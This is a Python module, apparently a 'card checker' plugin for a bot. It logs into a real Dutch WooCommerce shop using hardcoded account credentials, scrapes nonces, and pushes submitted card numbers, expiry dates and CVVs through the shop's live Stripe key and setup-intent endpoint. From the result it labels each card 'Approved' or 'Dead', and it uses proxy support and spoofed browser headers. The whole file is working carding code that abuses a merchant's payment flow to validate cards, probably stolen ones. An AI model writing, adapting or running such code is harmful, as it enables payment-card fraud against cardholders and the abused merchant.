import os
import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
import re
import json
import random
import string

def create_session_with_proxy(proxies: dict | None = None):
    """Create a requests session with proxy support"""
    session = requests.Session()
    
    # Apply explicit proxies if provided
    if proxies:
        session.proxies = proxies

    # Check if proxy environment variables are set
    http_proxy = os.environ.get('HTTP_PROXY')
    https_proxy = os.environ.get('HTTPS_PROXY')
    
    if http_proxy or https_proxy:
        session.proxies = {
            'http': http_proxy,
            'https': https_proxy
        }
    
    # Add retry mechanism
    retry_strategy = Retry(
        total=3,
        backoff_factor=1,
        status_forcelist=[429, 500, 502, 503, 504],
    )
    adapter = HTTPAdapter(max_retries=retry_strategy)
    session.mount("http://", adapter)
    session.mount("https://", adapter)
    
    return session

# --- Entry point expected by main.py ---
def Tele(cx=None, proxies=None, *args, **kwargs):
    try:
        # Extract CC details from the cx parameter
        if not cx:
            return "No card provided"
            
        # Parse the card details (assuming format: cardnumber|mm|yy|cvv)
        card_parts = cx.split('|')
        if len(card_parts) < 4:
            return "Invalid card format. Use: cardnumber|mm|yy|cvv"
            
        cc = card_parts[0].strip()
        mes = card_parts[1].strip()
        ano = card_parts[2].strip()
        cvv = card_parts[3].strip()
        
        # Create a session (with proxy if provided)
        r = create_session_with_proxy(proxies=proxies)
        headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/115.0.0.0 Safari/537.36',
        }
        
        # Step 1: Get initial page to extract nonce values
        get = r.get("https://flexestate.nl/my-account/", headers=headers)
        
        # Extract woocommerce-login-nonce
        try:
            login_nonce = re.findall(r'name="woocommerce-login-nonce" value="(.*?)"', get.text)[0]
        except:
            return "Failed to extract login nonce"
        
        # Step 2: Login to account
        login_data = {
            'username': 'xdxyros55@gmail.com',
            'password': 'Xyros@123',
            'woocommerce-login-nonce': login_nonce,
            '_wp_http_referer': '/my-account/',
            'login': 'Log in',
        }
        
        login_response = r.post('https://flexestate.nl/my-account/', headers=headers, data=login_data)
        
        # Step 3: Get payment methods page
        payment_methods_response = r.get('https://flexestate.nl/my-account/payment-methods/', headers=headers)
        
        # Step 4: Get add payment method page
        add_payment_response = r.get('https://flexestate.nl/my-account/add-payment-method/', headers=headers)
        
        # Extract fkwcs_nonce from the page - try multiple patterns
        fkwcs_nonce = None
        try:
            # Pattern 1: Look for fkwcs_nonce in a script tag
            fkwcs_nonce = re.findall(r'var fkwcs_nonce = ["\'](.*?)["\']', add_payment_response.text)[0]
        except:
            try:
                # Pattern 2: Look for fkwcs_nonce in a hidden input field
                fkwcs_nonce = re.findall(r'name=["\']fkwcs_nonce["\'] value=["\'](.*?)["\']', add_payment_response.text)[0]
            except:
                try:
                    # Pattern 3: Look for fkwcs_nonce in AJAX data
                    fkwcs_nonce = re.findall(r'fkwcs_nonce["\']:["\'](.*?)["\']', add_payment_response.text)[0]
                except:
                    try:
                        # Pattern 4: Look for any nonce value that might be related to Stripe
                        fkwcs_nonce = re.findall(r'nonce["\']:["\'](.*?)["\']', add_payment_response.text)[0]
                    except:
                        try:
                            # Pattern 5: Look for nonce in localized script data
                            fkwcs_nonce = re.findall(r'stripe_nonce["\']:["\'](.*?)["\']', add_payment_response.text)[0]
                        except:
                            # Last resort: try to find any nonce pattern
                            try:
                                fkwcs_nonce = re.findall(r'name=["\']_wpnonce["\'] value=["\'](.*?)["\']', add_payment_response.text)[0]
                            except:
                                return "Failed to extract fkwcs nonce"
        
        if not fkwcs_nonce:
            return "Failed to extract fkwcs nonce after multiple attempts"
        
        # Step 5: Create payment method with Stripe
        stripe_headers = {
            'authority': 'api.stripe.com',
            'accept': 'application/json',
            'accept-language': 'en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com',
            'referer': 'https://js.stripe.com/',
            'sec-ch-ua': '"Not-A.Brand";v="99", "Chromium";v="124"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-site',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36',
        }
        
        # Generate random GUID values
        guid = ''.join(random.choices(string.hexdigits.lower(), k=32)) + ''.join(random.choices(string.hexdigits.lower(), k=8))
        
        stripe_data = {
            'billing_details[name]': 'Card Holder',
            'billing_details[email]': 'xdxyros55@gmail.com',
            'billing_details[phone]': '',
            'billing_details[address][country]': 'NL',
            'type': 'card',
            'card[number]': cc.replace(" ", ""),
            'card[cvc]': cvv,
            'card[exp_year]': ano,
            'card[exp_month]': mes,
            'allow_redisplay': 'unspecified',
            'payment_user_agent': 'stripe.js/6675c28e57; stripe-js-v3/6675c28e57; payment-element; deferred-intent',
            'referrer': 'https://flexestate.nl',
            'time_on_page': '11719',
            'client_attribution_metadata[client_session_id]': ''.join(random.choices(string.hexdigits.lower(), k=8)) + '-' + ''.join(random.choices(string.hexdigits.lower(), k=4)) + '-' + ''.join(random.choices(string.hexdigits.lower(), k=4)) + '-' + ''.join(random.choices(string.hexdigits.lower(), k=4)) + '-' + ''.join(random.choices(string.hexdigits.lower(), k=12)),
            'client_attribution_metadata[merchant_integration_source]': 'elements',
            'client_attribution_metadata[merchant_integration_subtype]': 'payment-element',
            'client_attribution_metadata[merchant_integration_version]': '2021',
            'client_attribution_metadata[payment_intent_creation_flow]': 'deferred',
            'client_attribution_metadata[payment_method_selection_flow]': 'merchant_specified',
            'client_attribution_metadata[elements_session_config_id]': ''.join(random.choices(string.hexdigits.lower(), k=8)) + '-' + ''.join(random.choices(string.hexdigits.lower(), k=4)) + '-' + ''.join(random.choices(string.hexdigits.lower(), k=4)) + '-' + ''.join(random.choices(string.hexdigits.lower(), k=4)) + '-' + ''.join(random.choices(string.hexdigits.lower(), k=12)),
            'guid': guid,
            'muid': guid,
            'sid': guid,
            'key': 'pk_live_51QyZ9t02pzocnLTeF1d938D1mZxAgKmHsC9AbJVPvwqkWjIhwgydtUuMQPI9Xg2elFosv1cYT68TsPjEQEnfNttQ00arV3RMKI'
        }
        
        stripe_response = requests.post('https://api.stripe.com/v1/payment_methods', headers=stripe_headers, data=stripe_data)
        
        if stripe_response.status_code != 200:
            return f"Stripe payment method creation failed: {stripe_response.text}"
        
        try:
            payment_method_id = stripe_response.json()['id']
        except:
            return "Failed to extract payment method ID from Stripe response"
        
        # Step 6: Create setup intent
        ajax_headers = {
            'authority': 'flexestate.nl',
            'accept': 'application/json, text/javascript, */*; q=0.01',
            'accept-language': 'en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://flexestate.nl',
            'referer': 'https://flexestate.nl/my-account/add-payment-method/',
            'sec-ch-ua': '"Not-A.Brand";v="99", "Chromium";v="124"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36',
            'x-requested-with': 'XMLHttpRequest',
        }
        
        ajax_data = {
            'action': 'fkwcs_create_setup_intent',
            'fkwcs_nonce': fkwcs_nonce,
            'fkwcs_source': payment_method_id,
            'gateway_id': 'fkwcs_stripe',
        }
        
        ajax_response = r.post('https://flexestate.nl/wp-admin/admin-ajax.php', headers=ajax_headers, data=ajax_data)
        
        if ajax_response.status_code != 200:
            return f"AJAX request failed: {ajax_response.text}"
        
        # Try to parse the AJAX response
        try:
            setup_intent_data = ajax_response.json()
            
            if 'client_secret' in setup_intent_data:
                client_secret = setup_intent_data['client_secret']
                setup_intent_id = setup_intent_data.get('id', '')
            elif 'data' in setup_intent_data and 'client_secret' in setup_intent_data['data']:
                client_secret = setup_intent_data['data']['client_secret']
                setup_intent_id = setup_intent_data['data'].get('id', '')
            elif 'success' in setup_intent_data and setup_intent_data['success'] and 'data' in setup_intent_data:
                client_secret = setup_intent_data['data']['client_secret']
                setup_intent_id = setup_intent_data['data'].get('id', '')
            else:
                client_secret_match = re.search(r'client_secret["\']:["\'](.*?)["\']', ajax_response.text)
                setup_id_match = re.search(r'id["\']:["\'](.*?)["\']', ajax_response.text)
                
                if client_secret_match:
                    client_secret = client_secret_match.group(1)
                    setup_intent_id = setup_id_match.group(1) if setup_id_match else ''
                else:
                    return f"Unexpected AJAX response format: {ajax_response.text}"
                    
        except json.JSONDecodeError:
            client_secret_match = re.search(r'client_secret["\']:["\'](.*?)["\']', ajax_response.text)
            setup_id_match = re.search(r'id["\']:["\'](.*?)["\']', ajax_response.text)
            
            if client_secret_match:
                client_secret = client_secret_match.group(1)
                setup_intent_id = setup_id_match.group(1) if setup_id_match else ''
            else:
                return f"AJAX response is not JSON and no client_secret found: {ajax_response.text}"
        
        if not client_secret:
            return "Failed to extract client secret from AJAX response"
        
        # Extract setup_intent_id from client_secret if not already extracted
        if not setup_intent_id and client_secret.startswith('seti_'):
            setup_intent_id = client_secret.split('_secret_')[0]
        
        # Step 7: Confirm the setup intent
        confirm_data = {
            'payment_method': payment_method_id,
            'expected_payment_method_type': 'card',
            'use_stripe_sdk': 'true',
            'key': 'pk_live_51QyZ9t02pzocnLTeF1d938D1mZxAgKmHsC9AbJVPvwqkWjIhwgydtUuMQPI9Xg2elFosv1cYT68TsPjEQEnfNttQ00arV3RMKI',
            'client_secret': client_secret,
        }
        
        confirm_response = requests.post(
            f'https://api.stripe.com/v1/setup_intents/{setup_intent_id}/confirm',
            headers=stripe_headers,
            data=confirm_data,
        )
        
        if confirm_response.status_code != 200:
            return f"Setup intent confirmation failed: {confirm_response.text}"
        
        # Parse the response to determine if the card was approved
        try:
            confirm_data = confirm_response.json()
            status = confirm_data.get('status', '')
            
            if status == 'succeeded':
                return "Approved ✅"
            elif status == 'requires_payment_method':
                return "Dead ❌ Your Card has been declined"
            else:
                return f"Unexpected status: {status}"
        except:
            return "Failed to parse confirmation response"
        
    except Exception as e:
        return f"Error: {e}"